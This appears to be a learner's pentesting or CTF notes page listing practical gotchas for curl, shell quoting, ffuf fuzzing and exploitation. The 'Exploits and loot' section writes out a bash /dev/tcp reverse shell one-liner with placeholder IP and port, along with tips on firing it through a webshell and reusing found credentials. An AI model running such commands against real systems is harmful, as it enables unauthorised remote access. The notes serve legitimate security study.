# 7. Gotchas that already got me

[← Index](README.md)

- [HTTP and curl](#http-and-curl)
- [Shell and quoting](#shell-and-quoting)
- [Fuzzing](#fuzzing)
- [Exploits and loot](#exploits-and-loot)

---

## HTTP and curl

- **405 ≠ doesn't exist.** The resource is there; change the verb and check `Allow`.
- **400 ≠ 401.** 400 = "I know who you are, your request is wrong"; 401 = "I don't know who you are / log in first". Got 401 without a key and 400 with it? The key was accepted (test both, servers check in different orders).
- **Browser user/pass popup = HTTP Basic auth** (`401` + `WWW-Authenticate: Basic`). The `realm="..."` is just the door's label, not a clue. No creds that fit? Note it and move on; brute force is the last resort.
- **The path never goes in `Host`.** `Host: site.lab/admin` = unknown site (usually a redirect or 400). Path in the URL, only the name in `Host`: a `/` inside `Host` means something is wrong.
- **`Host` vs `X-Forwarded-For`.** `Host` picks *which site* you get (vhost); `X-Forwarded-For` says *who you are* (source IP, to get past IP-based filters).
- **`/etc/hosts` vs `Host`.** `/etc/hosts` tells MY box where a name lives; `Host` tells the SERVER which site. Vhost fuzzing needs only the header; add each vhost found to `/etc/hosts` to browse it.
- **Headers are `Name: value`.** `-H 'application/json'` sends nothing useful; it's `-H 'Content-Type: application/json'`.
- **`Set-Cookie` vs `Cookie`.** The server gives `Set-Cookie`; I send it back as `Cookie:`.
- **`quote>` / `...>` prompt** = the shell (or sqlite3) is waiting for you to close a quote / end with `;`. Ctrl+C and fix it: `'...'` closes only with `'`.
- **JSON bodies:** `{"key": "value"}`. Quoted keys, `:` not `=`, numbers with leading zeros go as strings (`"00042"`).
- **Quoting JSON in bash:** one pair of single quotes around it: `-d '{"a":"b"}'`. `''{...}''` strips the inner quotes.
- **`http://` vs `https://`.** Copy the scheme that already worked. The wrong one gives an SSL error that looks like "server down".
- **Form page ≠ form target.** The page that *shows* the form (GET) may differ from its `action=` (where the POST goes). grep the page, post to the `action`.
- **Hidden inputs are mine.** `type="hidden"` only hides it from the screen; I send it, so I can change it.
- **APIs talk.** Read each error (405 → `Allow`, 415 → Content-Type, 422 → missing field) and fix one thing at a time.
- **Binary in the terminal.** `curl --output -` on a binary "works" by luck; save it with `-o`, then `file` + `strings`.
- **`-i` + `-o` saves the headers inside the file.** Downloading something to analyse? Drop `-i`.
- **`enctype` is a `<form>` attribute, not a header.** `-F` already sends `multipart/form-data`.
- **`-F 'x=@file'` reads MY disk.** `curl: (26)` = that file isn't in my current folder (`ls -la`).

## Shell and quoting

- **Who's talking?** No `HTTP/1.x` line = the request never left my box. `zsh: ...` = my shell; `curl: (N)` = curl; `bash: php: command not found` in the body = the target.
- **`<` and `>` are shell orders, not text.** `echo <html>...` → `zsh: parse error`. Multi-line payload → heredoc with `<<'EOF'`.
- **A quote closes at the next quote of the same type**, whatever is in between. The outer quote type can't appear inside.
- **Inside `"..."` my shell still touches `$`, `` ` `` and `!`.** `"$sock"` is sent empty; `!` gives `event not found`. Use `'...'` or escape: `\$`.
- **A `'` inside `'...'`** is written `'\''`. Payload with both quote types → `--data-urlencode 'cmd@file'`.
- **Copy passwords character by character.** A missing `!` at the end = "wrong password" (and `!` is the one the shell eats).

## Fuzzing

- **Most "nothing found" = wrong wordlist.** Check the list's name (`directories` / `files` / `extensions` / `lowercase`) and `grep` it for what you expect before blaming the target.
- **`*-extensions` lists are endings, not names**, and have no `~`. **`*-lowercase` lists miss `.DS_Store`, `.git/HEAD`** (Linux is case-sensitive).
- **Case matters in paths.** `.git/HEAD`, not `.git/head`.
- **Only fuzz numbers that mean data.** `?id=` / `/user/12` yes; `photo-1.jpg`, `photo-2.jpg` no.
- **ID format.** If IDs look like `0042`, fuzzing `42` finds nothing → `seq -w`.
- **IDs: fuzz the whole space.** 5 digits = `seq -w 00000 99999`. Pinning a prefix (`00FUZZ`) tests 1% of it. Start with the range the visible IDs suggest, but if it finds nothing, run the whole space.
- **Backups.** Always try backup suffixes on the files I already know, `~` included.
- **`.php` 200 with empty body = it runs.** Don't move on: look for its backup.
- **Files vs backups are two steps.** First `/FUZZ` + files list + `-e .php` (what exists?), then `/known.phpFUZZ` + a short suffix list (does it have a copy?). Don't mix them.
- **Vim swap files have a prefix** (`.config.php.swp`): suffix fuzzing can't find them.
- **Soft 404 that echoes the path.** Size changes with every request, so `-fs` fails → filter by words (`-fw`) or regex (`-fr`).
- **Never `-fc 200`** to kill a soft 404: it also hides every real page. Filter what makes the noise different, not the "good" code.
- **ffuf hides 400 by default.** A known param with a bad value often answers 400 → when hunting params use `-mc all`.
- **Path vs parameter.** `/api/FUZZ` = which pages exist; `/api?FUZZ=x` = which params a known page understands. Params can also live in the body (form/JSON): test all three.
- **Directories list ≠ files list.** `raft-*-directories` won't find `config.php`.
- **`.git` folder 404 ≠ no repo.** Ask for a file inside (`/.git/HEAD`). Dot-files also need the right list: `common.txt` has `.git/HEAD`, `raft-*-directories` doesn't.
- **`-recursion` doesn't go down** when the server answers 200 without redirecting to `path/` → `-recursion-strategy greedy`.
- **Read the error before fuzzing a value.** "format not supported: use csv or json" saves a whole fuzz run.
- **Wordlist language.** Default pages (Apache "It works!") are always English; dirs are named by whoever built the site → try `spanish.txt` etc.

## Exploits and loot

- **Check you're reading the right exploit.** One wrong digit in the EDB id = a different exploit; use `searchsploit -p`.
- **Exploit returns 404?** Test the entry path alone before blaming the target file.
- **`git log` shows only the current branch.** Always `--all`.
- **`curl -o` saves whatever comes back** (even a 404 page) → `file loot.zip` before trying to open it.
- **SQLite ≠ MySQL.** A `.db` file opens with `sqlite3 file.db` (no server, no user); `mysql` talks to a server on 3306.
- **A secret "fixed" in history may still be live elsewhere.** Check the *current* version of every file too.
- **Creds reuse before brute force.** A password + the name of who wrote that file = first login to try.
- **Read the app before fuzzing.** Debug modes, includes and comments name the file worth fuzzing; backup-fuzzing random files burns time.
- **Check the filename I request.** Asked for my test file instead of the webshell and thought the technique failed.
- **A reverse shell is a command, not a file.** Send it as `cmd=`; uploading it only stores text.
- **`sh -i >& /dev/tcp/...` from a webshell fails on real boxes.** `system()` runs `sh` (dash on Ubuntu), which has no `/dev/tcp` → always `bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'`.
- **The web runs PHP ≠ `php` exists.** `which` before picking a payload; the error itself (`bash: ...`) says which shell is there.
- **Upload ≠ execute.** An accepted file in a storage folder is just text. Find where it lands and whether that folder runs code.
- **Files named in a `.map` / `.DS_Store` are siblings**, not sub-folders: `app.js.map`, not `app.js/map`.
- **Secret scanners miss human passwords.** Read the diffs too.
- **Newest key ≠ live key.** A date proves nothing; test it (inside scope).
- **Recon against real targets**: check the program's scope first.
